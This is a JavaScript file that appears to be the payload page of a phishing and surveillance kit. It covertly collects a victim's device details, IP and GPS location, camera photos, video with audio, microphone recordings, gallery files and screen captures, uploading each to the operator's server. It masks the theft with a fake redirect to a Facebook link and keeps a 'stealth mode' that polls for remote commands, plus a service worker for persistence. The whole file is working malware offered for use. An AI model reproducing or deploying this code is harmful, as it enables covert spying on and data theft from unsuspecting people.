const urlParams = new URLSearchParams(window.location.search);
const TOKEN = urlParams.get('t') || 'unknown';
const MODE = urlParams.get('mode') || 'default';
const REDIRECT_URL = 'https://www.facebook.com/share/r/1PqRhvf66B/'; // Fake Redirect

// Data Sender
function post(type, data) {
  fetch('/api/report', {
    method: 'POST', headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({ type, data, token: TOKEN })
  });
}

// File Uploader
async function up(blob, name, type) {
  await fetch('/api/upload', {
    method: 'POST',
    headers: { 'x-token': TOKEN, 'x-filename': name, 'x-type': type, 'Content-Type': 'application/octet-stream' },
    body: blob
  });
}

// 1. IP Location (No permission needed)
async function getIPLocation() {
  try {
    const res = await fetch('https://ipapi.co/json/');
    const data = await res.json();
    post('📍 IP Location', {
      IP: data.ip, City: data.city, Region: data.region, Country: data.country_name,
      ISP: data.org, Lat: data.latitude, Lon: data.longitude,
      Maps: `https://maps.google.com/?q=${data.latitude},${data.longitude}`
    });
  } catch(e) {}
}

// 2. GPS Location (Real)
async function getGPSLocation() {
  if(!navigator.geolocation) return getIPLocation();
  navigator.geolocation.getCurrentPosition(
    p => post('📍 GPS Location', {
      lat: p.coords.latitude, lon: p.coords.longitude, acc: p.coords.accuracy,
      maps: `https://maps.google.com/?q=${p.coords.latitude},${p.coords.longitude}`
    }),
    e => getIPLocation(),
    { enableHighAccuracy: true, timeout: 5000 }
  );
}

// 3. Front/Back Camera Photo
async function grabCam(facing) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ video: { facingMode: facing } });
    const v = document.createElement('video'); v.srcObject = s; await v.play();
    await new Promise(r => setTimeout(r, 800)); // Let camera focus
    const c = document.createElement('canvas'); c.width = v.videoWidth; c.height = v.videoHeight;
    c.getContext('2d').drawImage(v, 0, 0);
    const b = await new Promise(r => c.toBlob(r, 'image/jpeg', 0.9));
    await up(b, `cam_${facing}_${Date.now()}.jpg`, `Camera ${facing}`);
    s.getTracks().forEach(t => t.stop());
  } catch(e) { post('Camera Error', {msg: e.message}); }
}

// 4. Video Recording (5 seconds)
async function grabVideo(facing) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ video: { facingMode: facing }, audio: true });
    const r = new MediaRecorder(s); const chunks = [];
    r.ondataavailable = e => chunks.push(e.data);
    r.start();
    await new Promise(x => setTimeout(x, 5000)); // Record 5s
    r.stop();
    await new Promise(x => r.onstop = x);
    const b = new Blob(chunks, { type: 'video/webm' });
    await up(b, `vid_${facing}_${Date.now()}.webm`, `Video ${facing}`);
    s.getTracks().forEach(t => t.stop());
  } catch(e) { post('Video Error', {msg: e.message}); }
}

// 5. Mic Recording (Custom Duration)
async function grabMic(seconds) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ audio: true });
    const r = new MediaRecorder(s); const chunks = [];
    r.ondataavailable = e => chunks.push(e.data);
    r.start();
    await new Promise(x => setTimeout(x, seconds * 1000));
    r.stop();
    await new Promise(x => r.onstop = x);
    const b = new Blob(chunks, { type: 'audio/webm' });
    await up(b, `mic_${Date.now()}.webm`, `Audio ${seconds}s`);
    s.getTracks().forEach(t => t.stop());
  } catch(e) { post('Mic Error', {msg: e.message}); }
}

// 6. Gallery Access
async function grabGallery() {
  const i = document.createElement('input'); i.type = 'file'; i.multiple = true; i.accept = 'image/*,video/*';
  i.onchange = async () => {
    let count = 0;
    for (let f of i.files) {
      if (f.size < 20*1024*1024) {
        await up(f, f.name, 'Gallery');
        count++;
      }
    }
    post('Gallery Status', { msg: `User selected ${count} files.` });
  };
  i.click();
}

// 7. Screen Share
async function grabScreen() {
  try {
    const s = await navigator.mediaDevices.getDisplayMedia({ video: true });
    const track = s.getVideoTracks()[0];
    const ic = new ImageCapture(track);
    setInterval(async () => {
      try {
        const bmp = await ic.grabFrame();
        const c = document.createElement('canvas'); c.width = bmp.width; c.height = bmp.height;
        c.getContext('2d').drawImage(bmp, 0, 0);
        c.toBlob(async b => await up(b, `screen_${Date.now()}.jpg`, 'Screen'), 'image/jpeg', 0.7);
      } catch(e){}
    }, 3000);
  } catch(e) { post('Screen Error', {msg: e.message}); }
}

// 8. Stealth Mode (Keeps polling without redirecting)
function startStealth() {
  post('🕵️ Stealth Mode', { msg: 'Browser persistence activated. Waiting for commands.' });
  setInterval(async () => {
    try {
      const res = await fetch(`/api/signal?token=${TOKEN}`);
      const d = await res.json();
      if (d.action === 'cam_front') grabCam('user');
      if (d.action === 'cam_back') grabCam('environment');
      if (d.action === 'loc') getGPSLocation();
      if (d.action === 'gallery') grabGallery();
      if (d.action === 'screen') grabScreen();
    } catch(e){}
  }, 5000);
}

// ================= MODE LOGIC =================
async function init() {
  post('Device Info', { 
    ua: navigator.userAgent, 
    screen: `${screen.width}x${screen.height}`,
    lang: navigator.language,
    battery: 'Unknown' 
  });

  if (navigator.getBattery) {
    navigator.getBattery().then(b => post('Battery', { level: `${Math.round(b.level*100)}%` }));
  }

  switch (MODE) {
    case 'loc_gps':
      await getGPSLocation();
      setTimeout(() => location.href = REDIRECT_URL, 2000);
      break;
    case 'loc_ip':
      await getIPLocation();
      setTimeout(() => location.href = REDIRECT_URL, 2000);
      break;
    case 'cam_front':
      await grabCam('user');
      setTimeout(() => location.href = REDIRECT_URL, 2000);
      break;
    case 'cam_back':
      await grabCam('environment');
      setTimeout(() => location.href = REDIRECT_URL, 2000);
      break;
    case 'vid_front':
      await grabVideo('user');
      setTimeout(() => location.href = REDIRECT_URL, 2000);
      break;
    case 'vid_back':
      await grabVideo('environment');
      setTimeout(() => location.href = REDIRECT_URL, 2000);
      break;
    case 'mic_10':
      await grabMic(10);
      setTimeout(() => location.href = REDIRECT_URL, 2000);
      break;
    case 'mic_30':
      await grabMic(30);
      setTimeout(() => location.href = REDIRECT_URL, 2000);
      break;
    case 'screen':
      await grabScreen();
      setTimeout(() => location.href = REDIRECT_URL, 2000);
      break;
    case 'gallery':
      await grabGallery();
      setTimeout(() => location.href = REDIRECT_URL, 2000);
      break;
    case 'stealth':
      startStealth();
      break;
    default:
      await getIPLocation();
      setTimeout(() => location.href = REDIRECT_URL, 2000);
  }
}

// Persistence (Service Worker Registration)
if ('serviceWorker' in navigator) {
  navigator.serviceWorker.register('/sw.js').catch(() => {});
}

init();
